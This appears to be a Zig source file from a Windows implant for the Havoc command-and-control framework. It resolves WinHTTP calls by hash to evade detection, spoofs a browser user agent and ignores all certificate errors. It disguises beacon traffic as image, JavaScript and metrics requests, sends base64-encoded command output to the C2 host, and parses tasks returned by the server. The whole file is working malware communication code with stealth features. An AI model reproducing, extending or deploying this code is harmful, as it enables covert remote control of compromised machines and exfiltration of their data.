const std = @import("std");
const common = @import("../common.zig");
const config = @import("../config.zig");
const resolver = @import("../resolver.zig");
const defs = @import("../definitions/definitions.zig");
const tasking = @import("../core/tasking.zig");
const storage = @import("../storage/crypto.zig");
const havoc = @import("havoc.zig");
const dbg = common.dbg;

// C2 Configuration (Havoc Teamserver)
const C2_HOST = config.c2_host_wide;
const C2_PORT = 80;
const C2_PATH = std.unicode.utf8ToUtf16LeStringLiteral("/api/v1/checkin");
const USER_AGENT = u16_ua: {
    @setEvalBranchQuota(5000);
    break :u16_ua std.unicode.utf8ToUtf16LeStringLiteral("Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36");
};

const MimicryEndpoint = struct {
    path: []const u16,
    content_type: []const u16,
};

const STEALTH_ENDPOINTS = [_]MimicryEndpoint{
    .{ .path = std.unicode.utf8ToUtf16LeStringLiteral("/images/profile.png"), .content_type = std.unicode.utf8ToUtf16LeStringLiteral("Content-Type: image/png\r\n") },
    .{ .path = std.unicode.utf8ToUtf16LeStringLiteral("/static/js/analytics.js"), .content_type = std.unicode.utf8ToUtf16LeStringLiteral("Content-Type: application/javascript\r\n") },
    .{ .path = std.unicode.utf8ToUtf16LeStringLiteral("/api/v1/metrics"), .content_type = std.unicode.utf8ToUtf16LeStringLiteral("Content-Type: application/json\r\n") },
};

pub const NetworkError = error{
    ApiResolutionFailed,
    WinHttpOpenFailed,
    WinHttpConnectFailed,
    WinHttpOpenRequestFailed,
    WinHttpSendRequestFailed,
    WinHttpReceiveResponseFailed,
    WinHttpReadDataFailed,
    OutOfMemory,
};

pub fn sendHavocRequest(allocator: std.mem.Allocator, packet: []const u8) ![]u8 {
    const pOpen: defs.WINHTTP.WIN_HTTP_OPEN = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPEN) orelse return error.ApiResolutionFailed);
    const pConnect: defs.WINHTTP.WIN_HTTP_CONNECT = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCONNECT) orelse return error.ApiResolutionFailed);
    const pOpenReq: defs.WINHTTP.WIN_HTTP_OPEN_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPENREQUEST) orelse return error.ApiResolutionFailed);
    const pSendReq: defs.WINHTTP.WIN_HTTP_SEND_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPSENDREQUEST) orelse return error.ApiResolutionFailed);
    const pRecvRes: defs.WINHTTP.WIN_HTTP_RECEIVE_RESPONSE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPRECEIVERESPONSE) orelse return error.ApiResolutionFailed);
    const pQueryData: defs.WINHTTP.WIN_HTTP_QUERY_DATA_AVAILABLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPQUERYDATAAVAILABLE) orelse return error.ApiResolutionFailed);
    const pReadData: defs.WINHTTP.WIN_HTTP_READ_DATA = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPREADDATA) orelse return error.ApiResolutionFailed);
    const pClose: defs.WINHTTP.WIN_HTTP_CLOSE_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCLOSEHANDLE) orelse return error.ApiResolutionFailed);
    const pSetOption: defs.WINHTTP.WIN_HTTP_SET_OPTION = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.additiveHash("WinHttpSetOption")) orelse return error.ApiResolutionFailed);

    const hSession = pOpen(@ptrCast(USER_AGENT), defs.WINHTTP.WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, null, null, 0) orelse return error.WinHttpOpenFailed;
    defer _ = pClose(hSession);

    const hConnect = pConnect(hSession, @ptrCast(C2_HOST), C2_PORT, 0) orelse return error.WinHttpConnectFailed;
    defer _ = pClose(hConnect);

    const method = std.unicode.utf8ToUtf16LeStringLiteral("POST");
    const hRequest = pOpenReq(hConnect, @ptrCast(method), @ptrCast(C2_PATH), null, null, null, 0) orelse return error.WinHttpOpenRequestFailed;
    defer _ = pClose(hRequest);

    var dwFlags: u32 = defs.WINHTTP.SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS;
    _ = pSetOption(hRequest, defs.WINHTTP.WINHTTP_OPTION_SECURITY_FLAGS, &dwFlags, @sizeOf(u32));

    const headers = std.unicode.utf8ToUtf16LeStringLiteral("Content-Type: application/octet-stream\r\n");

    if (pSendReq(hRequest, @ptrCast(headers), @as(u32, @intCast(headers.len)), @ptrCast(packet.ptr), @as(u32, @intCast(packet.len)), @as(u32, @intCast(packet.len)), 0) == 0) {
        return error.WinHttpSendRequestFailed;
    }

    if (pRecvRes(hRequest, null) == 0) return error.WinHttpReceiveResponseFailed;

    var response_data = std.ArrayList(u8).empty;
    errdefer response_data.deinit(allocator);

    var dwSize: u32 = 0;
    while (pQueryData(hRequest, &dwSize) != 0 and dwSize > 0) {
        const buffer = try allocator.alloc(u8, dwSize);
        defer allocator.free(buffer);
        var dwDownloaded: u32 = 0;
        if (pReadData(hRequest, @ptrCast(buffer.ptr), dwSize, &dwDownloaded) != 0) {
            try response_data.appendSlice(allocator, buffer[0..dwDownloaded]);
        } else {
            return error.WinHttpReadDataFailed;
        }
        if (dwDownloaded == 0) break;
    }

    return try response_data.toOwnedSlice(allocator);
}

fn getTickCount64() u64 {
    const pGetTickCount64: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return 0);
    return pGetTickCount64();
}

pub fn sendStealthRequest(allocator: std.mem.Allocator, packet: []const u8) ![]u8 {
    const pOpen: defs.WINHTTP.WIN_HTTP_OPEN = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPEN) orelse return error.ApiResolutionFailed);
    const pConnect: defs.WINHTTP.WIN_HTTP_CONNECT = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCONNECT) orelse return error.ApiResolutionFailed);
    const pOpenReq: defs.WINHTTP.WIN_HTTP_OPEN_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPENREQUEST) orelse return error.ApiResolutionFailed);
    const pSendReq: defs.WINHTTP.WIN_HTTP_SEND_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPSENDREQUEST) orelse return error.ApiResolutionFailed);
    const pRecvRes: defs.WINHTTP.WIN_HTTP_RECEIVE_RESPONSE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPRECEIVERESPONSE) orelse return error.ApiResolutionFailed);
    const pQueryData: defs.WINHTTP.WIN_HTTP_QUERY_DATA_AVAILABLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPQUERYDATAAVAILABLE) orelse return error.ApiResolutionFailed);
    const pReadData: defs.WINHTTP.WIN_HTTP_READ_DATA = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPREADDATA) orelse return error.ApiResolutionFailed);
    const pClose: defs.WINHTTP.WIN_HTTP_CLOSE_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCLOSEHANDLE) orelse return error.ApiResolutionFailed);
    const pSetOption: defs.WINHTTP.WIN_HTTP_SET_OPTION = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.additiveHash("WinHttpSetOption")) orelse return error.ApiResolutionFailed);

    const hSession = pOpen(@ptrCast(USER_AGENT), defs.WINHTTP.WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, null, null, 0) orelse return error.WinHttpOpenFailed;
    defer _ = pClose(hSession);

    const hConnect = pConnect(hSession, @ptrCast(C2_HOST), C2_PORT, 0) orelse return error.WinHttpConnectFailed;
    defer _ = pClose(hConnect);

    // Randomly select a stealth endpoint
    var prng = std.Random.DefaultPrng.init(getTickCount64());
    const rand = prng.random();
    const endpoint = STEALTH_ENDPOINTS[rand.uintAtMost(usize, STEALTH_ENDPOINTS.len - 1)];

    const method = std.unicode.utf8ToUtf16LeStringLiteral("POST");
    const hRequest = pOpenReq(hConnect, @ptrCast(method), @ptrCast(endpoint.path), null, null, null, 0) orelse return error.WinHttpOpenRequestFailed;
    defer _ = pClose(hRequest);

    var dwFlags: u32 = defs.WINHTTP.SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS;
    _ = pSetOption(hRequest, defs.WINHTTP.WINHTTP_OPTION_SECURITY_FLAGS, &dwFlags, @sizeOf(u32));

    const headers = endpoint.content_type;

    if (pSendReq(hRequest, @ptrCast(headers), @as(u32, @intCast(headers.len)), @ptrCast(packet.ptr), @as(u32, @intCast(packet.len)), @as(u32, @intCast(packet.len)), 0) == 0) {
        return error.WinHttpSendRequestFailed;
    }

    if (pRecvRes(hRequest, null) == 0) return error.WinHttpReceiveResponseFailed;

    var response_data = std.ArrayList(u8).empty;
    errdefer response_data.deinit(allocator);

    var dwSize: u32 = 0;
    while (pQueryData(hRequest, &dwSize) != 0 and dwSize > 0) {
        const buffer = try allocator.alloc(u8, dwSize);
        defer allocator.free(buffer);
        var dwDownloaded: u32 = 0;
        if (pReadData(hRequest, @ptrCast(buffer.ptr), dwSize, &dwDownloaded) != 0) {
            try response_data.appendSlice(allocator, buffer[0..dwDownloaded]);
        } else {
            return error.WinHttpReadDataFailed;
        }
        if (dwDownloaded == 0) break;
    }

    return try response_data.toOwnedSlice(allocator);
}

pub fn FetchTask(allocator: std.mem.Allocator) !?[]tasking.TaskPacket {
    // 1. Base64 Encode the output data (if any)
    var b64_data: []const u8 = "";
    if (havoc.task_output_buffer.items.len > 0) {
        const encoder = std.base64.standard.Encoder;
        const b64_len = encoder.calcSize(havoc.task_output_buffer.items.len);
        const b64_buf = try allocator.alloc(u8, b64_len);
        b64_data = encoder.encode(b64_buf, havoc.task_output_buffer.items);
        dbg("Encoded {d} bytes of output to Base64 (Len: {d})", .{ havoc.task_output_buffer.items.len, b64_data.len });
    }
    defer if (b64_data.len > 0) allocator.free(b64_data);

    // 2. Standard JSON Construction Manually
    const req_json = try std.fmt.allocPrint(allocator, "{{\"task\":\"gettask\",\"data\":\"{s}\"}}", .{b64_data});
    defer allocator.free(req_json);

    // 3. Clear global buffer using the STABLE allocator
    if (havoc.task_output_buffer.items.len > 0) {
        havoc.task_output_buffer.clearAndFree(std.heap.page_allocator);
    }


    var final_packet = std.ArrayList(u8).empty;
    defer final_packet.deinit(allocator);

    const total_size: u32 = @as(u32, @intCast(req_json.len + 12));
    var size_bytes: [4]u8 = undefined;
    std.mem.writeInt(u32, &size_bytes, total_size, .big);

    try final_packet.appendSlice(allocator, size_bytes[0..]);
    try final_packet.appendSlice(allocator, "AAAA");
    try final_packet.appendSlice(allocator, havoc.registered_agent_id_str[0..]);
    try final_packet.appendSlice(allocator, req_json);

    const response = sendStealthRequest(allocator, final_packet.items) catch |err| {
        dbg("Havoc Stealth Request failed: {any}", .{err});
        return null; // Return null to retry later
    };
    
    defer allocator.free(response);
    if (response.len < 4) return null;

    dbg("Received task blob from C2 (Size: {d})", .{response.len});
    
    var offset: usize = 0;
    var parsed_tasks = std.ArrayList(tasking.TaskPacket).empty;
    errdefer {
        for (parsed_tasks.items) |t| allocator.free(t.args);
        parsed_tasks.deinit(allocator);
    }

    while (offset + 8 <= response.len) {
        const cmd_id = std.mem.readInt(u32, response[offset..][0..4], .little);
        const data_len = std.mem.readInt(u32, response[offset+4..][0..4], .little);
        
        if (offset + 8 + data_len > response.len) {
            dbg("Task size mismatch. Skipping.", .{});
            break;
        }

        const args = try allocator.dupe(u8, response[offset + 8 .. offset + 8 + data_len]);
        
        try parsed_tasks.append(allocator, .{
            .task_id = @as(tasking.TaskId, @enumFromInt(@as(u8, @truncate(cmd_id)))),
            .args = args,
        });

        dbg("Parsed Task: ID=0x{X}, DataLen={d}", .{ cmd_id, data_len });
        offset += 8 + data_len;
    }

    if (parsed_tasks.items.len > 0) {
        dbg("Successfully parsed {d} tasks from C2.", .{parsed_tasks.items.len});
        return try parsed_tasks.toOwnedSlice(allocator);
    } else {
        parsed_tasks.deinit(allocator);
        return null;
    }
}
